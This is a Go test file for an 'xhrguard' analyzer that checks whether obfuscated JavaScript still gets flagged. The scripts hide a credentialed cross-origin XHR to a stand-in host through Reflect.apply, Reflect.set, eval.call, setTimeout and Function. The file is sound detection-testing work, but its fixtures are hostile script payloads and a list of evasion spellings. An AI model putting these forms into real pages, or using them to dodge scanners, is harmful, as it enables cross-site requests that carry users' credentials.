package xhrguard

import (
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// 2026-12-30 wave4: Reflect.apply on open(), Reflect.set
// of withCredentials, and string-eval through .call/.apply
// all reach the same credentialed cross-origin call as
// the plain spelling. None was recognised: Reflect.apply
// and the eval forms hid the call entirely, Reflect.set
// downgraded it to the quiet cross-origin verdict.
func TestXhrguard20261230ReflectApplySetEvalCallApply(t *testing.T) {
	inner := `x.open("GET","https://evil.example.test/api");x.withCredentials=true`
	loud := []string{
		// Positive control: the plain spelling.
		`<script>` + inner + `</script>`,
		`<script>Reflect.apply(x.open,x,["GET","https://evil.example.test/api"]);x.withCredentials=true</script>`,
		`<script>Reflect.apply(Reflect.get(x,"open"),x,["GET","https://evil.example.test/api"]);x.withCredentials=true</script>`,
		`<script>window.Reflect.apply(x.open,x,["GET","https://evil.example.test/api"]);x.withCredentials=true</script>`,
		`<script>Reflect["ap"+"ply"](x.open,x,["GET","https://evil.example.test/api"]);x.withCredentials=true</script>`,
		`<script>const R=Reflect;R.apply(x.open,x,["GET","https://evil.example.test/api"]);x.withCredentials=true</script>`,
		`<script>const a=Reflect.apply;a(x.open,x,["GET","https://evil.example.test/api"]);x.withCredentials=true</script>`,
		`<script>x.open("GET","https://evil.example.test/api");Reflect.set(x,"withCredentials",true)</script>`,
		`<script>x.open("GET","https://evil.example.test/api");Reflect.set(x,"with"+"Credentials",true)</script>`,
		`<script>x.open("GET","https://evil.example.test/api");const s=Reflect.set;s(x,"withCredentials",true)</script>`,
		`<script>eval.call(window,'` + inner + `')</script>`,
		`<script>eval.apply(window,['` + inner + `'])</script>`,
		`<script>window.eval.call(window,'` + inner + `')</script>`,
		`<script>const e=eval;e.call(window,'` + inner + `')</script>`,
		`<script>setTimeout.call(window,'` + inner + `',0)</script>`,
		`<script>setInterval.apply(window,['` + inner + `',0])</script>`,
		`<script>Function.call(null,'` + inner + `')()</script>`,
		`<script>Function.apply(null,['` + inner + `'])()</script>`,
	}
	for _, body := range loud {
		entries := Analyze([]models.Exchange{page("https://app.example.test/x", body)})
		e, ok := verdicts(entries)[VerdictCredentialedCrossOrigin]
		if !ok || !e.Loud || e.Hits != 1 {
			t.Errorf("body %s entries = %+v, want one loud credentialed cross-origin", body, entries)
		}
	}
	// Shadowed / non-global / dynamic forms claim nothing
	// loud; Reflect.set(...,false) stays quiet cross-origin.
	for _, body := range []string{
		`<script>const Reflect={apply:function(){}};Reflect.apply(x.open,x,["GET","https://evil.example.test/api"]);x.withCredentials=true</script>`,
		`<script>obj.Reflect.apply(x.open,x,["GET","https://evil.example.test/api"]);x.withCredentials=true</script>`,
		`<script>Reflect.apply(x.open,x,args);x.withCredentials=true</script>`,
		`<script>Reflect.apply(x.send,x,[]);x.withCredentials=true</script>`,
		`<script>function eval(s){}eval.call(window,'` + inner + `')</script>`,
		`<script>obj.eval.call(window,'` + inner + `')</script>`,
		`<script>const s='` + inner + `';</script>`,
	} {
		entries := Analyze([]models.Exchange{page("https://app.example.test/x", body)})
		if len(entries) != 0 {
			t.Errorf("body %s entries = %+v, want none", body, entries)
		}
	}
	entries := Analyze([]models.Exchange{page("https://app.example.test/x",
		`<script>x.open("GET","https://evil.example.test/api");Reflect.set(x,"withCredentials",false)</script>`)})
	if e, ok := verdicts(entries)[VerdictCrossOrigin]; !ok || e.Loud || len(entries) != 1 {
		t.Errorf("Reflect.set false entries = %+v, want one quiet cross-origin", entries)
	}
	// Host folding: WHATWG/IDNA reads a fullwidth host and
	// a punycode label as the same host as their ASCII /
	// unicode spellings, so these are same-origin, not a
	// loud credentialed cross-origin call.
	for _, tc := range []struct{ pageURL, body string }{
		{"https://app.example.test/x",
			"<script>x.open(\"GET\",\"https://\uFF41pp.example.test/api\");x.withCredentials=true</script>"},
		{"https://münchen.example.test/x",
			`<script>x.open("GET","https://xn--mnchen-3ya.example.test/api");x.withCredentials=true</script>`},
		{"https://xn--mnchen-3ya.example.test/x",
			"<script>x.open(\"GET\",\"https://münchen.example.test/api\");x.withCredentials=true</script>"},
	} {
		entries := Analyze([]models.Exchange{page(tc.pageURL, tc.body)})
		if e, ok := verdicts(entries)[VerdictSameOrigin]; !ok || e.Loud || len(entries) != 1 {
			t.Errorf("page %s body %s entries = %+v, want one quiet same-origin",
				tc.pageURL, tc.body, entries)
		}
	}
}
